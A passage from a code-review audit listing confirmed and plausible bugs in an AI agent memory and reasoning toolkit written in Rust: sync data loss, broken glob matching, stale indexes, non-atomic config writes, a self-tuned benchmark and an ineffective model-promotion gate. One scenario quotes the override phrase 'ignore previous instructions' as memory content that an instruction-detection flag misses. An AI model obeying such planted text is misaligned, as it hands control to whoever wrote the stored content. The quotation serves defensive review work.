`crates/ax-memory/src/anchors.rs:152` · important · correctness · effort M · **CONFIRMED**

- **Problem:** The rename detector self-joins graph_node_versions on body_hash for any two keys with valid_to IS NULL and moves anchors from the lexicographically smaller key to the larger one whenever the larger exists. But body_hash is blake3(name + '\n' + signature) (sync_capture.rs:106,116), not a body hash, and valid_to is only closed when a newer version of the same key is recorded. The guard `old_exists.is_some() && old_key == new_key` can never be true because the join requires a.node_key < b.node_key. The comment even says 'or both present with equal body'.
- **Scenario:** Two files each define `fn db_err(pool: &SqlitePool, e: impl Display) -> AxError` (this crate has six) or `fn new() -> Self`. A memory anchored to the first file's symbol is, on the next sync (ax-core finalize calls this every sync), re-anchored to the other file's symbol and the original anchor row is deleted, although nothing was renamed. LIMIT 500 without ORDER BY makes which pairs are processed arbitrary.
- **Fix:** Only treat a pair as a rename when the old key no longer exists in nodes and the new key first appeared in the same sync; require a real body hash (source slice) plus same kind; close valid_to for removed nodes so dead versions leave the join. Add a test with two live same-signature functions asserting no anchor moves.
- **Verifier:** anchors.rs:152-158 self-joins graph_node_versions on body_hash with a.node_key < b.node_key, valid_to IS NULL, LIMIT 500 and no ORDER BY. body_hash comes from record_node_version (graph_history.rs:40), which hashes version.body. sync_capture.rs:106 sets that body to name + newline + signature. So two live symbols in different files with the same name and signature share a hash. The guard at line 181 (`old_key == new_key`) can never be true under the `<` join, so the only skip left is new_exists.is_none(). When both nodes exist, anchors on the smaller key are inserted on the larger key and the original rows are deleted (lines 190-201). ax-core lib.rs:1148 calls reanchor_renames on every sync finalize.

#### I228. Folder sync deletes doc memories when the folder is unreachable or a file is skipped

`crates/ax-memory/src/folder_sync.rs:171` · important · correctness · effort S · **CONFIRMED**

- **Problem:** candidates() swallows read_dir errors and returns an empty map, and read_folder counts oversize, over-limit and unreadable files as 'skipped' without removing them from the `stale` map. Everything left in `stale` is then deleted. sync_folder never checks that root exists.
- **Scenario:** A vault folder lives on an external or network drive that is unmounted when the scheduled resync runs: every doc memory of that folder is deleted and the report shows removed = N. A file that is temporarily locked, or grows past 256 KiB, or is file number 2001, likewise loses its existing memory.
- **Fix:** Return an error when the root is missing or unreadable, and keep (remove from `stale` without updating) ids of files that were skipped for size, limit or read errors; only delete ids whose file is confirmed absent.
- **Verifier:** candidates() does `let Ok(entries) = read_dir(..) else { continue }`, so an unreadable or missing root gives an empty map. read_folder counts oversize files, files past the 2,000 cap and read errors as skipped without removing their ids from `stale`. sync_folder (lines 171-175) then deletes every id left in `stale`. The production caller, ax-web vault_folders.rs::sync_one (used by the scheduled resync), passes folder.path straight through without checking that it exists.

#### I229. when: glob matching ignores everything after the first '*'

`crates/ax-memory/src/prospective.rs:36` · important · correctness · effort S · **CONFIRMED**

- **Problem:** when_matches takes the text before the first '*' as `prefix` and returns `value.starts_with(prefix) || value.contains(prefix)`. The suffix is never checked and a leading '*' gives an empty prefix, which matches every value. Non-glob patterns match by substring. The only test asserts a positive case.
- **Scenario:** A memory tagged `when:file:*.sql` (shown by ax_guard in ax-mcp tools.rs:2132) fires for every file; `when:file:src/*.rs` fires for src/app.ts and for vendor/src/x.py. Because the caller takes the first two hits from the 200 most recently updated memories, the relevant prospective memory is crowded out.
- **Fix:** Use a real glob matcher (globset is already common in the workspace) anchored on the whole path, and add negative tests for suffix and leading-star patterns.
- **Verifier:** prospective.rs:36-38: the code takes the text before the first '*' as prefix and returns `value.starts_with(prefix) || value.contains(prefix)`. The suffix is never checked. A leading '*' leaves an empty prefix, and contains("") is true for every value, so `*.sql` matches everything. `src/*.rs` matches `src/app.ts` and also `vendor/src/x.py`, because of contains. Non-glob patterns fall back to substring matching at line 40. The only test (66-76) checks a positive glob case.

#### I230. link_memories rejects 'renamed' and 'corroborates', and both callers discard the error

`crates/ax-memory/src/store.rs:271` · important · correctness · effort S · **CONFIRMED**

- **Problem:** MEMORY_LINK_KINDS does not contain 'renamed' or 'corroborates'. anchors.rs:202 calls link_memories(.., "renamed") and extract.rs:107 calls link_memories(.., "corroborates"), both with `let _ =`. The call always returns Err('unknown memory link kind') so these links are never written.
- **Scenario:** reanchor_renames reports moved anchors but the node:old -> node:new 'renamed' link that archive spreading could follow does not exist; corroborate_lessons bumps confidence yet leaves no trace of why, and can be called repeatedly to push confidence to 1.0 because there is no link row to make it idempotent.
- **Fix:** Add the two kinds to MEMORY_LINK_KINDS (and the DB check if any), stop discarding the Result, and make corroborate_lessons bump confidence only when the link insert affected a row.
- **Verifier:** MEMORY_LINK_KINDS (store.rs:253-263) holds in_session, follows, produced, changed, touches, committed_as, derived_from, supersedes and source. Neither 'renamed' nor 'corroborates' is in it. link_memories returns Err('unknown memory link kind') at line 271-272 before inserting anything. anchors.rs:202-208 and extract.rs:107 both drop the result with `let _ =`. corroborate_lessons then raises confidence by 0.1 unconditionally, with no link row to make the call idempotent. brain.rs:189 lists 'renamed' as a kind that spreading follows, but no such link is ever written.

#### I231. update() leaves search_text, instruction_like, trust/status and anchors from the old content

`crates/ax-memory/src/store.rs:1465` · important · correctness · effort M · **CONFIRMED**

- **Problem:** remember_with_id computes search_text (the stemmed, camel-split FTS column weighted 2.0), instruction_like, origin/trust_level, foreign status and file anchors. update() rewrites title, body, tags, files and the embedding only. The memories_au trigger re-indexes FTS with the stale search_text.
- **Scenario:** A memory about 'parseHttpResponse' is rewritten to describe 'tokenBudget'. Queries for 'parse http' still match it through search_text while 'token budget' only matches via the unstemmed body column; a body edited to contain 'ignore previous instructions' keeps instruction_like = 0; changed files keep anchors to the old files and get none for the new ones.
- **Fix:** Extract one function that derives all dependent columns from a MemoryRow and call it from both remember_with_id and update (single UPDATE statement), then re-run auto_attach after dropping anchors for removed files.
- **Verifier:** remember_with_id (store.rs:431-456) computes origin, trust_level, search_text and instruction_like and runs auto_attach_memory. update() (store.rs:1464-1470) sets only title, body, kind, tags, files, confidence, updated_at, embedding and embedding_model. The memories_au trigger (migrations.rs:670-675) re-inserts NEW.search_text into FTS, so the stale stemmed text stays indexed. instruction_like and file anchors are not recomputed either. trust/origin depend on source/kind, so they only drift when kind changes, a minor part of the claim. The core claims (search_text, instruction_like, anchors) hold.

#### I232. Editing a memory deletes its explicit triggers

`crates/ax-memory/src/store.rs:1486` · important · correctness · effort S · **CONFIRMED**

- **Problem:** update() calls brain::register_cues(pool, &row, &[]). register_cues first runs DELETE FROM memory_cues WHERE memory_id = ? and then re-adds only automatic cues plus the passed triggers, which are empty here. Triggers stored through remember_with_triggers are therefore lost on any update (ax-web handle_update, the WebDAV writer, import_shared's update branch, folder sync).
- **Scenario:** User saves a memory with trigger 'release-checklist' via ax_remember, later fixes a typo in the web UI. ax_recall cue='release-checklist' now returns nothing and preflight no longer ranks it as a trigger hit.
- **Fix:** In register_cues, read existing source='trigger' rows before the delete and keep them when the caller passes no triggers (or delete only non-trigger rows), and add a test that update preserves triggers.
- **Verifier:** update() (store.rs:1485-1486) calls brain::register_cues(pool, &row, &[]). register_cues (brain.rs:363-372) first runs DELETE FROM memory_cues WHERE memory_id = ?. It then re-adds only title, tag, file and symbol cues, plus the passed triggers, which are empty here. remember_with_triggers (lib.rs:185-192) stores explicit triggers only as memory_cues rows with source 'trigger', not as tags or any other column. Any update therefore drops them.

#### I233. delete() removes only the memories row and leaves cues, links, anchors, access log and vectors behind

`crates/ax-memory/src/store.rs:1539` · important · correctness · effort S · **CONFIRMED**

- **Problem:** delete() runs a single DELETE FROM memories. It is the function behind the web UI delete handler, folder sync removal and remove_folder_memories. Only purge_memory cleans memory_cues, memory_links and the vec map, and even purge leaves memory_anchors and memory_access. The schema has no cascading foreign keys; the integrity pass repairs cues and links only.
- **Scenario:** Deleting an archived doc memory leaves its memory_vec row: archive KNN keeps returning that rowid, it is dropped by the join, and the query yields fewer than k results. Orphan anchors keep participating in the recall PageRank self-join (store.rs:923) and in the per-sync refresh loop; overused-cue counts stay inflated by deleted rows.
- **Fix:** Make delete() remove dependent rows in one transaction (shared helper with purge_memory, which then only adds the tombstone), including memory_anchors, memory_access and memory_vec.
- **Verifier:** store.rs:1539-1548: delete() runs only DELETE FROM memories. Its non-purge callers are the web handle_delete (ax-web/src/memory.rs:812), dav/fs.rs:798 and folder_sync.rs:172/183. The only triggers on memories are the FTS triggers (migrations.rs:662-674). memory_anchors (migration 41) and memory_access (migration 42) have no foreign key or cascade. purge_memory (store.rs:1552-1611) removes memory_vec/map, cues and links, but not anchors or access. The recall PageRank edge query (store.rs:923-927) self-joins memory_anchors without joining memories, so deleted ids still feed edges.

#### I234. Shared export only looks at the 10,000 most recently updated rows of any kind

`crates/ax-memory/src/sync.rs:65` · important · correctness · effort S · **CONFIRMED**

- **Problem:** export_shared calls list(pool, 10_000, 0), which orders all memories (turns, file_change, graph_diff, activity, docs) by updated_at DESC, and then filters for the shared tag. Rows beyond the first 10,000 are never considered, with no warning. The file is also rewritten in place rather than via temp file + rename.
- **Scenario:** In a repository with more than 10,000 automatically captured rows (graph_diff rows alone reach that quickly), older memories tagged 'shared' silently disappear from .ax/memory/shared.jsonl on the next export; teammates keep stale copies and a crash during write leaves a truncated committed file.
- **Fix:** Select candidates in SQL (enabled = 1, kind not recall-only, tag match via json_each) without a row cap, order by id for stable diffs, and write atomically.
- **Verifier:** sync.rs:64 calls list(pool, 10_000, 0) and ignores the returned total. list (store.rs:1335-1354) runs MEMORY_SELECT ORDER BY updated_at DESC LIMIT ? across every kind. The shared-tag filter is applied in Rust afterwards, so shared rows beyond the newest 10,000 are dropped with no warning. The output is written with a plain std::fs::write(&out_path, body) at sync.rs:76, with no temp file and rename.

#### I235. import_shared overwrites newer local edits with older shared rows

`crates/ax-memory/src/sync.rs:102` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The skip condition is `existing.updated_at >= row.updated_at && body equal && title equal`. When the local row is newer and differs, the condition is false and the code falls through to update() with the older imported content. There is no last-writer-wins check, the loop is not transactional (a bad line aborts after earlier lines were applied) and update() resets updated_at to now so the stale content then looks newest.
- **Scenario:** A developer edits a shared memory locally, then a post-merge hook imports a shared.jsonl exported before that edit. The local edit is silently replaced and its triggers are wiped (see update finding).
- **Fix:** Skip when existing.updated_at >= row.updated_at regardless of content; only update when the incoming row is strictly newer, preserve the incoming updated_at, and wrap the import in one transaction.
- **Verifier:** sync.rs:102-108 skips a row only when the local copy is at least as new AND title and body are equal. A newer, differing local row falls through to store::update (store.rs:1450), which writes the imported title, body and tags, sets updated_at = now_ms() and confidence 1.0, and re-registers cues with &[]. Import is a plain per-line loop with `?` on the parse (line 98) and no transaction, so a bad line aborts after earlier writes. It is reachable from ax-cli memory import, ax-share sync.rs:85 and ax-docs-catalog lib.rs:256.

#### I236. Node version 'body' is only name + signature, so anchor staleness never fires on body edits

`crates/ax-memory/src/sync_capture.rs:106` · important · correctness · effort M · **CONFIRMED**

- **Problem:** record_versions_for_paths builds `body = format!("{name}\n{signature}")` and hashes that as body_hash. A new version is recorded only when name or signature changes. refresh_anchor_flags (documented as 'body hash drifted') therefore cannot detect that the code a memory is anchored to was rewritten. The loop also issues one SELECT per node plus one insert per changed node with no transaction.
- **Scenario:** A memory 'parse() must not allocate' is anchored to fn parse. The function body is completely rewritten with the same signature; sync records no new version, the anchor stays stale=0 and the memory keeps being presented as current.
- **Fix:** Hash the node's stored source slice (file_contents by start_line..end_line) or reuse the indexer's content hash; fetch the latest hashes for all nodes of a path in one query and write inside one transaction.
- **Verifier:** sync_capture.rs:106 builds body = format!("{name}\n{signature}"). A new version is written only when that hash differs from the latest one (lines 116-119), so a body rewrite that keeps the signature records no version. refresh_anchor_flags compares the stored hash with the live hash (anchors.rs:112-133), so the anchor stays stale=0. The loop runs one SELECT per node plus record_node_version's several statements per changed node, with no transaction.

#### I237. Default model 'gpt-oss-120b' is used for every provider, so auto-detected and set-endpoint configurations call a model the provider does not have

`crates/ax-reasoning/src/config.rs:364` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The model falls back to the Cerebras-specific "gpt-oss-120b" regardless of URL. detect_provider() returns only (url, key, key_env) and drops spec.default_model, and `ax offload set-endpoint` writes an OffloadConfig with no model. Only the init-seeded path stores the provider's default model.
- **Scenario:** OPENAI_API_KEY is set, no config: resolve_offload gives url=https://api.openai.com/v1, model=gpt-oss-120b. Every explore makes a request that returns 404 model_not_found; synthesize_offload returns None silently, so each ax_explore pays a wasted network round trip (up to the 20 s timeout) and the user never learns why offload does nothing. Same for `ax offload set-endpoint https://api.groq.com/openai/v1`.
- **Fix:** Look up the provider spec by URL in resolve_offload (and return default_model from detect_provider) and use its default_model when none is configured; when no default exists (Together, Fireworks, OpenRouter) report offload as misconfigured in offload_status instead of sending a request that must fail.
- **Verifier:** The model resolves to AX_OFFLOAD_MODEL, then config.model, then the literal "gpt-oss-120b" (config.rs:362-364). detect_provider returns only (url, key, key_env) and ignores spec.default_model (config.rs:229-242). `ax offload set-endpoint` builds OffloadConfig { url, ..Default } with no model (ax-cli/src/commands/offload.rs:20-27). So an auto-detected OpenAI or set-endpoint Groq setup asks for a model id those providers do not serve under that name. Failures return None silently (reasoner.rs:126-137), so every explore pays a failed round trip of up to timeout_ms (20000 by default). Only the init seed path (config.rs:312-314) stores the provider default.

#### I238. Request always carries `reasoning_effort`, and any upstream rejection is swallowed silently

`crates/ax-reasoning/src/reasoner.rs:99` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The body always includes "reasoning_effort" (default "low"). OpenAI-compatible endpoints reject this parameter for non-reasoning models (the catalog's own defaults gpt-4o and llama-3.3-70b-versatile are non-reasoning). On any non-2xx status or transport error the function returns None, logging only when AX_OFFLOAD_DEBUG=1 and only at tracing debug level (lines 126-137), and the response body with the provider's error message is never read.
- **Scenario:** `ax init` seeds OpenAI with model gpt-4o. Each explore gets HTTP 400 for the unsupported parameter; the caller falls back to raw explore text. `ax offload status` shows enabled=true, the user sees no error anywhere and believes offload works, while every explore pays an extra failed request.
- **Fix:** Send reasoning_effort only when the user configured an effort (or retry once without it on a 400). On failure log at warn level, without the key, including the status and a truncated response body, at least once per process; consider returning a Result so `ax offload status`/a test command can show the last error.
- **Verifier:** The body always includes "reasoning_effort": cfg.effort, which defaults to "low" (reasoner.rs:95-104, config.rs:405-407). The init seed for OpenAI stores model gpt-4o (config.rs:134, 312-314), a non-reasoning model that OpenAI rejects with HTTP 400 for this parameter. On a non-2xx status or a transport error the function returns None, logs only at tracing::debug and only when AX_OFFLOAD_DEBUG=1, and never reads the response body (reasoner.rs:126-137). maybe_synthesize_explore then quietly falls back to the raw text (reasoner.rs:146-149). offload_status still reports enabled=true.

#### I239. Backup restore is lossy and unverified; the backup module has no production caller

`crates/ax-memory/src/backup.rs:178` · important · reliability · effort M · **CONFIRMED**

- **Problem:** restore_from_backup feeds each row through remember_with_id, which sets created_at/updated_at to now, confidence 1.0, enabled = 1, recomputes tier and stamps the current session/turn. The manifest checksum and count are never checked, a malformed line aborts mid-way with earlier rows already written, and files are written directly to their final path. Both writers load the whole vault via list(pool, 1_000_000, 0) and are near-identical copies. No crate calls write_full_backup, write_incremental_backup or restore_from_backup, while brain::search_backups (Depth::Backup) decompresses every file in that directory per query.
- **Scenario:** Restoring a year of turn memories gives every turn today's timestamp: history ordering is lost, prune_turns keeps them hot for another 90 days and disabled memories come back enabled. A truncated .zst from a crash during write is restored partially without any error about the checksum.
- **Fix:** Insert restored rows with their original timestamps, confidence, enabled and tier in one transaction; verify blake3 against the manifest first; write via temp file + rename; share one writer for full/incremental; either wire the feature into a command or remove it and Depth::Backup.
- **Verifier:** restore_from_backup calls remember_with_id (store.rs:361-458). That function sets created_at = updated_at = now, confidence 1.0 and enabled = 1, derives tier from kind and calls stamp_current_turn. The manifest count and checksum are never read. A parse error at backup.rs:158 aborts after earlier rows were written. Both writers call list(pool, 1_000_000, 0) and are near-duplicates, and files go straight to their final path. The only callers outside the module are tests (ax-memory/tests/*, ax-cli/tests/memory_parity.rs). brain::search_backups reads .ax/backups/memory on every query.

#### I240. Manual BEGIN/COMMIT on a pooled connection leaks an open write transaction on cancellation

`crates/ax-memory/src/brain.rs:1195` · important · reliability · effort S · **PLAUSIBLE**

- **Problem:** capture_graph_episodes acquires a pool connection, executes a literal BEGIN and later COMMIT or ROLLBACK. If the future is dropped between them (request cancelled, task aborted, timeout around sync), no rollback runs and the connection goes back to the pool still inside a transaction holding its locks. If COMMIT itself fails, no rollback is attempted either.
- **Scenario:** A sync is cancelled while the per-node loop is running. The next caller that happens to get this connection writes inside the abandoned transaction (never committed), and other connections get 'database is locked' until the pool recycles it.
- **Fix:** Use pool.begin() and pass &mut *tx (sqlx rolls back on drop); ensure_vec_table already runs before the transaction, so nothing prevents this.
- **Verifier:** brain.rs:1194-1211 does acquire a pooled connection and issue a literal BEGIN, then COMMIT or ROLLBACK by hand. A failed COMMIT returns through `?` at line 1204 with no ROLLBACK, so the connection goes back to the pool still inside its transaction. The cancellation case also has a real mechanism: if the future is dropped mid-loop, no guard runs, and a raw BEGIN bypasses sqlx's own Transaction tracking. I could not confirm that any caller actually wraps this in a timeout or abort, or whether the pool's release or ping logic notices the open transaction. Reachability and impact are therefore not proven.

#### I241. file_change memories are created in the hot tier on every sync and never pruned

`crates/ax-memory/src/turns.rs:49` · important · reliability · effort M · **CONFIRMED**

- **Problem:** capture_affected_paths writes one file_change memory per synced path. tier_for_kind does not list 'file_change', so these rows are t2 (long-term, hot) with an embedding and symbol cues for every symbol in the file. prune_turns only demotes kind 'turn'. Without .ax/turns/current.json the id is hash('sync\nindex\npath'), so INSERT OR IGNORE records only the first change of a path ever, with a frozen timestamp; with a current.json one row per turn and file accumulates forever.
- **Scenario:** An active repo accumulates tens of thousands of hot file_change rows. They count toward hot_memory_count and the 20,000-rowid window in fts_ranking (pushing recall onto the slow path), are scanned by explicit recall's brute-force vector pass, fill the 10,000-row export window, and their title/file cues compete with durable memories in prompt_cues before being filtered out after truncate(limit).
- **Fix:** Give file_change tier t1 with the same retention/demotion as turns (or write it straight to t3), include the content hash in the id so repeated changes are recorded, and exclude the kind in prompt_cues' SQL.
- **Verifier:** ax-core lib.rs:1128 calls capture_affected_paths on every scoped sync. It writes one row per path through save_file_changes (turns.rs:49) with kind file_change. stamp_memory then sets tier_for_kind('file_change'), which is t2 because that kind is not in the archive list. prune_turns demotes only kind 'turn' (turns.rs:718). Without .ax/turns/current.json, current_session_turn returns ('sync','index'), so the id is frozen per path and INSERT OR IGNORE keeps only the first row. hot_memory_count counts these t1/t2 rows. Preflight ranking and inject do exclude file_change, so the impact is mainly on hot-set size and explicit recall. The mechanism holds.

#### I242. write_offload_config / write_provider_catalog overwrite an unparsable ~/.ax/config.json and can panic on a non-object root

`crates/ax-reasoning/src/config.rs:81` · important · reliability · effort S · **CONFIRMED**

- **Problem:** Both writers read the file with `.ok().and_then(from_str().ok()).unwrap_or(json!({}))` and then write the result back with fs::write. A read error or a JSON syntax error is treated as an empty config, so the user's `index` section (extensions, exclude, includeIgnored) is replaced by a file holding only `offload`/`offload_catalog`. The write is not atomic (no temp file + rename) and there is no lock, so two processes doing read-modify-write lose each other's update. `root["offload"] = ...` (line 90) and `root["offload_catalog"] = ...` (line 255) panic if the root is a JSON array, string or number.
- **Scenario:** A user hand-edits ~/.ax/config.json and leaves a trailing comma, then runs `ax init` (write_provider_catalog) or `ax offload set-endpoint`: the whole file is silently replaced and their index settings are gone. With a file containing `[]`, `ax init` panics in serde_json's IndexMut.
- **Fix:** Distinguish NotFound (start from {}) from other read/parse errors (return Err naming the file and the parse error). Require an object root, otherwise return Err. Write through a temp file in the same directory and rename. Share one helper for both functions; ideally share it with the code that writes the `index` section.
- **Verifier:** write_offload_config (config.rs:81-84) and write_provider_catalog (config.rs:246-249) turn both read errors and JSON parse errors into json!({}) and then fs::write the result. A config file with a syntax error therefore loses its `index` section. The write is a plain fs::write with no temp-file rename and no lock. serde_json's IndexMut<&str> panics when the Value is not an Object or Null, so `root["offload"] = ...` (line 90) and `root["offload_catalog"] = ...` (line 255) panic on a root of `[]`, a string or a number. For the catalog, root.get on an array returns None, so execution reaches the panicking index. write_provider_catalog runs on every `ax init` (ax-cli/src/commands/init.rs:295).

#### I243. refresh_anchor_flags is one-way and does 3-4 queries per anchor on every sync

`crates/ax-memory/src/anchors.rs:92` · important · performance · effort M · **CONFIRMED**

- **Problem:** Every sync loads all memory_anchors and runs an existence query, two body_hash queries and possibly an UPDATE per row, outside a transaction. auto_attach_memory anchors a memory to every node of each of its files, so the table grows as memories x symbols-per-file. Flags are only ever set to 1: an orphan whose node reappears (file restored, branch switch) or a stale anchor is never cleared, and already-orphaned rows are re-updated and re-counted on every run.
- **Scenario:** 200 memories each naming two files with 80 symbols gives ~32,000 anchors, so about 100,000 statements per sync even for a one-file change. Switching to a branch without a file and back leaves its anchors orphan=1 forever.
- **Fix:** Replace the loop with two set-based UPDATE statements (orphan = NOT EXISTS node; stale = stored hash <> live hash) that also reset flags to 0, scoped to the node keys touched by the sync.
- **Verifier:** anchors.rs:85-147 loads every memory_anchors row with no filter on orphan or stale. For each row it runs a nodes-existence query, two body_hash queries and possibly an UPDATE, all outside a transaction. The only UPDATEs set orphan = 1 or stale = 1; nothing ever resets them to 0. Rows that are already orphaned are updated and counted again on every run. ax-core lib.rs:1152 calls it on every sync. auto_attach_memory (lines 58-78) anchors a memory to every node in each of its files, so the table grows multiplicatively. The 100,000-statement figure is an estimate, but the mechanism holds.

#### I244. Graph episode fingerprint includes line numbers, and capture runs two statements per node on every sync

`crates/ax-memory/src/brain.rs:1112` · important · performance · effort M · **CONFIRMED**

- **Problem:** The fingerprint is name|kind|file|signature|start|end. Inserting one line near the top of a file changes start/end of every symbol below it, so each is written as a 'changed' graph_diff memory (row + embedding + vec0 insert + cues). The function also loads all nodes and issues a SELECT and an UPSERT per node regardless of what changed, inside one long write transaction, and it is called unconditionally at the end of every sync.
- **Scenario:** Adding an import to a 60-function file produces 60 permanent 'changed function X' archive memories that say nothing changed semantically. On a 16,000-node graph each sync executes about 32,000 statements here even when one file changed; the archive and memory_vec grow without bound.
- **Fix:** Drop start/end from the fingerprint (or hash the symbol source), load graph_symbol_state into a map once, restrict the pass to nodes of the synced paths, and upsert only rows whose fingerprint differs.
- **Verifier:** brain.rs:1112-1115 builds the fingerprint as name|kind|file_path|signature|start|end, so shifting lines marks every symbol below the edit as 'changed' and calls write_graph_episode for each. The function loads every node and runs a SELECT plus an UPSERT per node inside a single BEGIN transaction (capture_graph_episodes). ax-core lib.rs:1140 calls it unconditionally at the end of every sync, scoped or full.

#### I245. normalize_search_text is quadratic in document length

`crates/ax-memory/src/search_text.rs:62` · important · performance · effort S · **CONFIRMED**

- **Problem:** For every token whose Dutch stem differs, `out.iter().any(|t| t == &nl_stem)` scans the entire output vector built so far for the whole document, not just the current token's entries. The check is also inconsistent: the English stem is pushed without any dedup.
- **Scenario:** Folder sync imports up to 2,000 Markdown files of up to 256 KiB each. One such file yields roughly 40-80 thousand output tokens, so normalising it performs on the order of 10^8-10^9 string comparisons; reindex_memory_fts hits the same cost for every row with empty search_text.
- **Fix:** Compare the Dutch stem only against the entries pushed for the current token (lower and en_stem), which is what the intent appears to be.
- **Verifier:** search_text.rs:62: for each token whose Dutch stem differs, `!out.iter().any(|t| t == &nl_stem)` scans the whole output vector built so far for the entire input. The English stem at 57-60 is pushed with no dedup check, so the two checks are inconsistent. normalize_search_text is called on full title and body at store.rs:433 (insert) and store.rs:1627 (reindex), so large doc bodies pay O(n^2) for every stem not already present. The scan stops early only when a match is found.

#### I246. Every hot recall fetches up to 20,000 rowids and inlines them into the FTS SQL text

`crates/ax-memory/src/store.rs:719` · important · performance · effort M · **CONFIRMED**

- **Problem:** fts_ranking selects all hot rowids, formats them into `memories_fts.rowid IN (1,2,3,...)` and prepares that string. The SQL differs whenever the hot set changes, so sqlx's per-connection statement cache fills with unique statements of up to ~150 KB each. vector_ranking and find_similar additionally load every hot embedding BLOB and score it in Rust on each call. This runs on every ax_preflight.
- **Scenario:** With 15,000 hot rows (easy once file_change rows accumulate) each preflight transfers 15,000 integers, builds and parses a ~100 KB statement, and reads ~15 MB of embeddings; at 20,000 rows the code silently switches to a different query plan.
- **Fix:** Use a subquery (`rowid IN (SELECT rowid FROM memories WHERE enabled = 1 AND tier IN ('t1','t2') AND status IN (...))`) or a join with the filter pushed down, and keep hot embeddings in an in-memory cache invalidated on write (or use the existing vec0 table for hot rows too).
- **Verifier:** store.rs:704-743: on the hot path fts_ranking runs `SELECT rowid ... LIMIT 20000` with no kind filter, joins every rowid into the SQL string as `memories_fts.rowid IN ({list})`, and prepares that string with format!. When there are 20,000 rows or more it falls through to the other query at 754-765. file_change rows are tier t2 (tier_for_kind in brain.rs:26-38 falls through to TIER_SEMANTIC = 't2'), so they count toward the hot set. vector_ranking (775-809) loads every hot embedding BLOB and computes cosine in Rust on each call. recall_scoped calls both through try_join (store.rs:869-872). Both mechanisms hold as described.

#### I247. recall_scoped does per-hit queries and PMI re-reads 2,000 memory bodies per call

`crates/ax-memory/src/store.rs:938` · important · performance · effort M · **CONFIRMED**

- **Problem:** For every fused id the loop runs get() and access_times() separately, and the 'why' closure re-allocates and lowercases title+body once per query term. Before ranking, pmi::expand_with_pmi (pmi.rs:39) loads title and body of up to 2,000 enabled memories of any kind (LIMIT without ORDER BY, so an arbitrary and unstable subset that includes 256 KiB doc bodies and turn transcripts) and tokenises them all, on every hot recall once the vault has more than 64 hot rows. lib.rs then calls is_injectable once per match.
- **Scenario:** A preflight with limit 5 fuses up to 40 ids: 80+ point queries plus a multi-megabyte PMI scan per prompt. Results can differ between identical prompts because the PMI sample is whatever 2,000 rows SQLite returns first.
- **Fix:** Fetch rows and access times with one IN query each, lowercase each memory text once, and compute PMI from a cached term co-occurrence table restricted to durable kinds with a deterministic ORDER BY.
- **Verifier:** store.rs:938-985: for each fused id the loop calls get(pool, id) and then access_times(pool, id), which is two point queries per id. The `why` closure rebuilds and lowercases `format!(title body)` once per query term. Overfetch is max(limit*4, 20) for each of the two lists, so up to about 40 ids can come in. store.rs:836-841 calls pmi::expand_with_pmi whenever hot_memory_count > 64. pmi.rs:39 runs `SELECT title, body FROM memories WHERE enabled = 1 LIMIT 2000` with no kind or tier filter and no ORDER BY, then tokenises and sorts every body. Which 2,000 rows are sampled is therefore up to SQLite, so the set is not deterministic.

#### I248. The public 'ax' benchmark score does not exercise ax recall and is tuned on the evaluated sets

`crates/ax-memory/src/bench.rs:493` · important · tests · effort M · **CONFIRMED**

- **Problem:** score_dataset_with_ax ignores its pool (`_pool`) and, contrary to its doc comment ('Each evidence doc is seeded as a memory'), calls score_public_with_ax, a separate in-memory BM25 with its own k1/b, coverage weight and sibling boost whose constants are documented as 'locked on LongMemEval-S / LoCoMo'. The result is reported as `summary` ('ax retrieval') with a recall_at_5_delta versus BM25. None of store::recall_scoped (FTS5 weights, RRF, vector leg, coverage abstention) is measured. This 1,250-line harness is also compiled into the production library, and production recall reads AX_MEMORY_BENCH_* env switches on its hot path (store.rs:863, 1002, 1062, 1292).
- **Scenario:** A regression in fts_ranking or drop_weak_term_matches leaves the LongMemEval/LoCoMo numbers unchanged, while documentation quotes those numbers as evidence for the shipped recall quality.
- **Fix:** Either seed the cases into a temp vault and rank with recall() as the comment says, or rename the output to what it is (text-stack BM25 variant) and report held-out numbers; move bench.rs behind a `bench` feature or into the test crate and replace env switches with a test-only options struct.
- **Verifier:** bench.rs:493-518: score_dataset_with_ax takes `_pool` (unused). Its doc says each evidence doc 'is seeded as a memory', but the function parses the cases and calls score_public_with_ax (bench.rs:523), an in-memory loop that ranks with ax_text_rank and bm25_rank only. ax_text_rank (bench.rs:584-594) is a dual BM25 mix plus a sibling boost, and its doc says the hyperparameters were 'locked on LongMemEval-S / LoCoMo'. The result is returned as `summary` (documented at line 436 as 'ax retrieval') with recall_at_5_delta. store::recall_scoped is never called, so FTS5 bm25 weights, RRF, the vector leg and abstention go unmeasured. lib.rs:11 exports `pub mod bench` in the production library, and store.rs reads AX_MEMORY_BENCH_* env vars at lines 863, 1002, 1062-1065 and 1292.


### ax-neural, ax-pi (13)

#### I249. Promotion gate does not look at the model being promoted

`crates/ax-neural/src/learning.rs:101` · important · correctness · effort M · **CONFIRMED**

- **Problem:** promotion_allowed ignores both caller flags and then runs bakeoff::baseline_report on the built-in fixture. That report scores hash-v1 and the lexical challenger; it has no input from the candidate model id, version, checksum or metrics. Its result is the same for every call, so the gate reduces to `explicit == true`. The doc comment says promotion is gated on 'a measured bake-off', and dispatch.rs:329-337 still reads beatsBaseline/regressionsClear, which suggests a check that does not exist. Each promote also opens a temp database and runs the whole benchmark for nothing.
- **Scenario:** An agent calls `register {modelId:"x", version:"1", checksum:"anything"}` then `promote {modelId:"x", version:"1", explicit:true}` over MCP. The model was never evaluated, its registered metrics are `{}`, and it is promoted; status then lists it under promotedModels.
- **Fix:** Gate on evidence about the candidate: require a stored evaluation row for that model id/version (metrics_json or neural evaluation table) that beats the baseline on paraphrase and does not regress the locked families. Remove the ignored parameters from the signature and from the dispatch arguments, or reject the call when they are passed.
- **Verifier:** learning.rs:101-114 discards both claimed flags. It runs baseline_report(CODING_FIXTURE), which takes no model input, and checks locked_families_clear on hash-v1's fused families. The result does not depend on the model being promoted. store.rs:343-366 adds only two checks: the id is not hash-v1, and the (model_id, version) row exists. dispatch.rs:320-338 still reads beatsBaseline and regressionsClear and forwards them, but they are ignored. Register followed by promote with explicit:true therefore promotes an unevaluated model.

#### I250. Every project edge becomes a 'verified' prediction with confidence 1.0

`crates/ax-neural/src/predict.rs:68` · important · correctness · effort M · **CONFIRMED**

